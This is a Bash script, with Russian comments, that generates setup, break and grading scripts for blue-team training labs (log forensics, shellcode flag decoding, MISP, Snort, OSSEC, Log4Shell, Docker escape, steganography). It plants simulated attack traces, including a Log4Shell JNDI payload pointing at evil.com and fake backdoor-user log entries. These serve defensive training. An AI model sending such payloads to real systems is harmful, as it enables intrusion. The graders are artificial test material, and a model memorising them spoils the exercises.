#!/bin/bash
# fix_missing.sh – дополняет недостающие скрипты в сценариях blue-team

BASE_DIR="$(cd "$(dirname "$0")" && pwd)"

# Функция создания setup.sh
create_setup() { cat > "$1" << 'EOF'
#!/bin/bash
EOF
    cat >> "$1"
}

# Функция создания break.sh
create_break() { cat > "$1" << 'EOF'
#!/bin/bash
EOF
    cat >> "$1"
}

# Функция создания check.sh
create_check() { cat > "$1" << 'EOF'
#!/bin/bash
EOF
    cat >> "$1"
}

# ============ lab/middle/incident-timeline ============
DIR="$BASE_DIR/lab/middle/incident-timeline"
if [ ! -f "$DIR/setup.sh" ]; then
    create_setup "$DIR/setup.sh" << 'SETUP'
EVIL_TIME="10:$(printf "%02d" $((RANDOM % 60))):$(printf "%02d" $((RANDOM % 60)))"
cat >> /var/log/auth.log << EOF
May 15 10:00:00 server sshd[1234]: Accepted password for sandbox from 192.168.200.50 port 22
May 15 10:01:00 server sudo: sandbox : TTY=pts/0 ; PWD=/home/sandbox ; USER=root ; COMMAND=/usr/sbin/useradd backdoor
EOF
cat >> /var/log/syslog << EOF
May 15 $EVIL_TIME server CRON[9999]: (root) CMD (/tmp/evil.sh)
EOF
mkdir -p /home/sandbox
echo "$EVIL_TIME" > /home/sandbox/.lab_expected
chown root:root /home/sandbox/.lab_expected
chmod 600 /home/sandbox/.lab_expected
SETUP
    chmod +x "$DIR/setup.sh"
fi

if [ ! -f "$DIR/check.sh" ]; then
    create_check "$DIR/check.sh" << 'CHECK'
EXPECTED_FILE="/home/sandbox/.lab_expected"
ANSWER_FILE="/home/sandbox/evil_start_time.txt"
if [ ! -f "$EXPECTED_FILE" ]; then echo "Ошибка окружения."; exit 1; fi
EXPECTED_TIME=$(cat "$EXPECTED_FILE")
USER_TIME=$(tr -d '[:space:]' < "$ANSWER_FILE" 2>/dev/null)
if [ "$USER_TIME" != "$EXPECTED_TIME" ]; then
    echo "Неверное время."
    exit 1
fi
if grep -q "$EXPECTED_TIME.*evil.sh" /var/log/syslog; then
    exit 0
else
    echo "Запись о запуске evil.sh не найдена."
    exit 1
fi
CHECK
    chmod +x "$DIR/check.sh"
fi

# ============ lab/senior/shellcode-analysis ============
DIR="$BASE_DIR/lab/senior/shellcode-analysis"
if [ ! -f "$DIR/setup.sh" ]; then
    create_setup "$DIR/setup.sh" << 'SETUP'
FLAG="flag{$(openssl rand -hex 4)}"
KEY=0xAA
ENCODED_BYTES=$(python3 -c "
flag = '$FLAG'
encoded = ','.join([hex(b ^ $KEY) for b in flag.encode()])
print(encoded)
")
cat > /tmp/shellcode.S << EOF
.section .data
.global flag
flag:
    .byte $ENCODED_BYTES
.section .text
.globl _start
_start:
    mov \$60, %rax
    xor %rdi, %rdi
    syscall
EOF
as -o /tmp/shellcode.o /tmp/shellcode.S
ld -o /home/sandbox/exploit.bin /tmp/shellcode.o
chown sandbox:sandbox /home/sandbox/exploit.bin
mkdir -p /home/sandbox
echo "$FLAG" > /home/sandbox/.lab_expected
chown root:root /home/sandbox/.lab_expected
chmod 600 /home/sandbox/.lab_expected
SETUP
    chmod +x "$DIR/setup.sh"
fi

if [ ! -f "$DIR/check.sh" ]; then
    create_check "$DIR/check.sh" << 'CHECK'
EXPECTED_FILE="/home/sandbox/.lab_expected"
ANSWER_FILE="/home/sandbox/shellcode_flag.txt"
if [ ! -f "$EXPECTED_FILE" ]; then echo "Ошибка окружения."; exit 1; fi
EXPECTED_FLAG=$(cat "$EXPECTED_FILE")
USER_FLAG=$(tr -d '[:space:]' < "$ANSWER_FILE" 2>/dev/null)
if [ "$USER_FLAG" != "$EXPECTED_FLAG" ]; then
    echo "Неверный флаг."; exit 1
fi
DATA_HEX=$(objdump -s -j .data /home/sandbox/exploit.bin 2>/dev/null | awk 'NR>4{print $2 $3 $4 $5}' | tr -d ' ')
DECODED=$(python3 -c "
import sys
hex_str = '$DATA_HEX'
data = bytes.fromhex(hex_str)
decoded = bytes([b ^ 0xAA for b in data]).decode('ascii', errors='ignore')
if '$EXPECTED_FLAG' in decoded:
    print('OK')
")
if [ "$DECODED" == "OK" ]; then
    exit 0
else
    echo "Закодированный флаг не найден в секции .data."; exit 1
fi
CHECK
    chmod +x "$DIR/check.sh"
fi

# ============ lab/senior/misp-query ============
DIR="$BASE_DIR/lab/senior/misp-query"
if [ ! -f "$DIR/setup.sh" ]; then
    create_setup "$DIR/setup.sh" << 'SETUP'
C2_IP="198.51.100.$((RANDOM % 200 + 1))"
C2_DOMAIN="evil$RANDOM.example.com"
cat > /home/sandbox/misp_config.txt << EOF
MISP_URL=http://127.0.0.1:8080
MISP_KEY=testkey123
EOF
chown sandbox:sandbox /home/sandbox/misp_config.txt
cat > /tmp/misp_server.py << EOF
import http.server, json, sys
class MISPHandler(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        if self.path == '/events/index':
            self.send_response(200)
            self.send_header('Content-type', 'application/json')
            self.end_headers()
            event = {"Event": {"info": "C2 activity", "Attribute": [
                {"type": "ip-dst", "value": "$C2_IP"},
                {"type": "domain", "value": "$C2_DOMAIN"}
            ]}}
            self.wfile.write(json.dumps(event).encode())
        else:
            self.send_error(404)
http.server.HTTPServer(('127.0.0.1', 8080), MISPHandler).serve_forever()
EOF
nohup python3 /tmp/misp_server.py &>/dev/null &
disown
sleep 1
echo "$C2_DOMAIN" > /home/sandbox/.lab_expected
chown root:root /home/sandbox/.lab_expected
chmod 600 /home/sandbox/.lab_expected
SETUP
    chmod +x "$DIR/setup.sh"
fi

if [ ! -f "$DIR/check.sh" ]; then
    create_check "$DIR/check.sh" << 'CHECK'
EXPECTED_FILE="/home/sandbox/.lab_expected"
ANSWER_FILE="/home/sandbox/c2_domain.txt"
if [ ! -f "$EXPECTED_FILE" ]; then echo "Ошибка окружения."; exit 1; fi
EXPECTED_DOMAIN=$(cat "$EXPECTED_FILE")
USER_DOMAIN=$(tr -d '[:space:]' < "$ANSWER_FILE" 2>/dev/null)
if [ "$USER_DOMAIN" != "$EXPECTED_DOMAIN" ]; then
    echo "Неверный домен."; exit 1
fi
exit 0
CHECK
    chmod +x "$DIR/check.sh"
fi

# ============ lab/senior/ossec-config ============
DIR="$BASE_DIR/lab/senior/ossec-config"
if [ ! -f "$DIR/setup.sh" ]; then
    create_setup "$DIR/setup.sh" << 'SETUP'
systemctl start ossec 2>/dev/null || true
> /var/ossec/logs/alerts/alerts.log
touch /var/www/html/.ossec_test
sleep 5
/var/ossec/bin/ossec-syscheck 2>/dev/null || true
sleep 2
SETUP
    chmod +x "$DIR/setup.sh"
fi

if [ ! -f "$DIR/check.sh" ]; then
    create_check "$DIR/check.sh" << 'CHECK'
FLAG_FILE="/home/sandbox/ossec_ready.txt"
if [ ! -f "$FLAG_FILE" ] || [ "$(cat $FLAG_FILE)" != "READY" ]; then
    echo "Флаг не установлен."; exit 1
fi
if ! grep -q '/var/www/html' /var/ossec/etc/ossec.conf; then
    echo "Правило для /var/www/html не настроено."; exit 1
fi
if grep -q '/var/www/html' /var/ossec/logs/alerts/alerts.log; then
    exit 0
else
    echo "Алерт в логах не найден."; exit 1
fi
CHECK
    chmod +x "$DIR/check.sh"
fi

# ============ lab/senior/snort-lua ============
DIR="$BASE_DIR/lab/senior/snort-lua"
if [ ! -f "$DIR/setup.sh" ]; then
    create_setup "$DIR/setup.sh" << 'SETUP'
cat > /tmp/httpreq.txt << EOF
GET / HTTP/1.1
Host: example.com
User-Agent: wget/1.0
EOF
text2pcap /tmp/httpreq.txt /home/sandbox/test.pcap
chown sandbox:sandbox /home/sandbox/test.pcap
snort -c /etc/snort/snort.lua -r /home/sandbox/test.pcap -l /var/log/snort 2>/dev/null &
SNORT_PID=$!
wait $SNORT_PID
SETUP
    chmod +x "$DIR/setup.sh"
fi

if [ ! -f "$DIR/check.sh" ]; then
    create_check "$DIR/check.sh" << 'CHECK'
FLAG_FILE="/home/sandbox/snort_alert.txt"
RULES_FILE="/etc/snort/rules/local.rules"
if [ ! -f "$FLAG_FILE" ] || [ "$(cat $FLAG_FILE)" != "ALERT" ]; then
    echo "Флаг не установлен."; exit 1
fi
if [ ! -f "$RULES_FILE" ]; then
    echo "Файл правил не создан."; exit 1
fi
if ! grep -q 'content:"wget"' "$RULES_FILE"; then
    echo "Правило не содержит искомой строки."; exit 1
fi
if [ -f /var/log/snort/alert ]; then
    if grep -q 'wget' /var/log/snort/alert; then
        exit 0
    else
        echo "Алерт не содержит 'wget'."; exit 1
    fi
else
    echo "Лог alert отсутствует."; exit 1
fi
CHECK
    chmod +x "$DIR/check.sh"
fi

# ============ lab/senior/kernel-audit ============
DIR="$BASE_DIR/lab/senior/kernel-audit"
if [ ! -f "$DIR/setup.sh" ]; then
    create_setup "$DIR/setup.sh" << 'SETUP'
TARGET_FILE="/etc/shadow"
EVIL_PID=$((RANDOM % 30000 + 1000))
cat >> /var/log/kern.log << EOF
May 20 10:15:30 server kernel: [12345.678] splice: overwriting read-only file $TARGET_FILE (Dirty Pipe attempt) pid=$EVIL_PID
EOF
mkdir -p /home/sandbox
echo "FILE:$TARGET_FILE PID:$EVIL_PID" > /home/sandbox/.lab_expected
chown root:root /home/sandbox/.lab_expected
chmod 600 /home/sandbox/.lab_expected
SETUP
    chmod +x "$DIR/setup.sh"
fi

if [ ! -f "$DIR/check.sh" ]; then
    create_check "$DIR/check.sh" << 'CHECK'
EXPECTED_FILE="/home/sandbox/.lab_expected"
ANSWER_FILE="/home/sandbox/dirtypipe_findings.txt"
if [ ! -f "$EXPECTED_FILE" ]; then echo "Ошибка окружения."; exit 1; fi
EXPECTED=$(cat "$EXPECTED_FILE")
USER_ANSWER=$(tr -d '[:space:]' < "$ANSWER_FILE" 2>/dev/null)
if [ "$USER_ANSWER" != "$EXPECTED" ]; then
    echo "Неверные данные."
    exit 1
fi
exit 0
CHECK
    chmod +x "$DIR/check.sh"
fi

# ============ chaos/senior/log4shell ============
DIR="$BASE_DIR/chaos/senior/log4shell"
# break.sh уже есть? проверим
if [ ! -f "$DIR/break.sh" ]; then
    create_break "$DIR/break.sh" << 'BREAK'
mkdir -p /var/log/vulnapp
cat > /var/log/vulnapp/app.log << EOF
2026-05-22 10:00:00 INFO Processing request with User-Agent: \${jndi:ldap://evil.com/a}
EOF
BREAK
    chmod +x "$DIR/break.sh"
fi

if [ ! -f "$DIR/check.sh" ]; then
    create_check "$DIR/check.sh" << 'CHECK'
FLAG_FILE="/home/sandbox/log4j_blocked.txt"
PAYLOAD_FILE="/home/sandbox/log4j_payload.txt"
if [ ! -f "$FLAG_FILE" ] || [ "$(cat $FLAG_FILE)" != "BLOCKED" ]; then
    echo "Флаг не установлен."; exit 1
fi
if [ ! -f "$PAYLOAD_FILE" ]; then
    echo "Файл с вредоносным payload не найден."; exit 1
fi
EXPECTED_PAYLOAD="jndi:ldap://evil.com/a"
USER_PAYLOAD=$(tr -d '[:space:]' < "$PAYLOAD_FILE")
if [ "$USER_PAYLOAD" != "$EXPECTED_PAYLOAD" ]; then
    echo "Неверный payload."; exit 1
fi
if ! sudo iptables -L INPUT -n | grep -q 'tcp dpt:8080'; then
    echo "Порт 8080 не заблокирован."; exit 1
fi
exit 0
CHECK
    chmod +x "$DIR/check.sh"
fi

# ============ chaos/senior/docker-escape ============
DIR="$BASE_DIR/chaos/senior/docker-escape"
if [ ! -f "$DIR/break.sh" ]; then
    create_break "$DIR/break.sh" << 'BREAK'
echo 'type=SYSCALL msg=audit(1621680000.0:123): arch=c000003e syscall=165 success=no exit=-13 a0=7f... a1=... a2=... a3=... items=1 ppid=... pid=999 auid=... uid=0 gid=0 euid=0 suid=0 fsuid=0 egid=0 sgid=0 fsgid=0 tty=pts0 ses=... comm="mount" exe="/usr/bin/mount" key="docker_escape"' >> /var/log/audit/audit.log
BREAK
    chmod +x "$DIR/break.sh"
fi

if [ ! -f "$DIR/check.sh" ]; then
    create_check "$DIR/check.sh" << 'CHECK'
FLAG_FILE="/home/sandbox/escape_blocked.txt"
if [ ! -f "$FLAG_FILE" ] || [ "$(cat $FLAG_FILE)" != "BLOCKED" ]; then
    echo "Флаг не установлен."; exit 1
fi
if systemctl is-active docker &>/dev/null; then
    echo "Docker всё ещё запущен."; exit 1
fi
if ! grep -q 'key="docker_escape"' /var/log/audit/audit.log; then
    echo "Записи о попытке побега не найдены в audit.log."; exit 1
fi
exit 0
CHECK
    chmod +x "$DIR/check.sh"
fi

# ============ chaos/senior/stego-image ============
DIR="$BASE_DIR/chaos/senior/stego-image"
if [ ! -f "$DIR/break.sh" ]; then
    create_break "$DIR/break.sh" << 'BREAK'
C2_IP="10.0.0.$((RANDOM % 100 + 1))"
convert -size 10x10 xc:white /tmp/cat.jpg 2>/dev/null || cp /opt/training/blank.jpg /tmp/cat.jpg
echo "$C2_IP" | steghide embed -cf /tmp/cat.jpg -ef - -p "secret" -f 2>/dev/null
mv /tmp/cat.jpg /home/sandbox/cat.jpg
chown sandbox:sandbox /home/sandbox/cat.jpg
echo "$C2_IP" > /root/c2_ip.txt
BREAK
    chmod +x "$DIR/break.sh"
fi

if [ ! -f "$DIR/check.sh" ]; then
    create_check "$DIR/check.sh" << 'CHECK'
FLAG_FILE="/home/sandbox/stego_blocked.txt"
IP_FILE="/home/sandbox/stego_ip.txt"
if [ ! -f "$FLAG_FILE" ] || [ "$(cat $FLAG_FILE)" != "BLOCKED" ]; then
    echo "Флаг не установлен."; exit 1
fi
if [ ! -f "$IP_FILE" ]; then
    echo "Файл с IP не найден."; exit 1
fi
USER_IP=$(tr -d '[:space:]' < "$IP_FILE")
EXPECTED_IP=$(cat /root/c2_ip.txt)
if [ "$USER_IP" != "$EXPECTED_IP" ]; then
    echo "Неверный IP."; exit 1
fi
if ! sudo iptables -L INPUT -n | grep -q "$EXPECTED_IP"; then
    echo "IP не заблокирован."; exit 1
fi
exit 0
CHECK
    chmod +x "$DIR/check.sh"
fi

echo "✅ Недостающие скрипты добавлены."
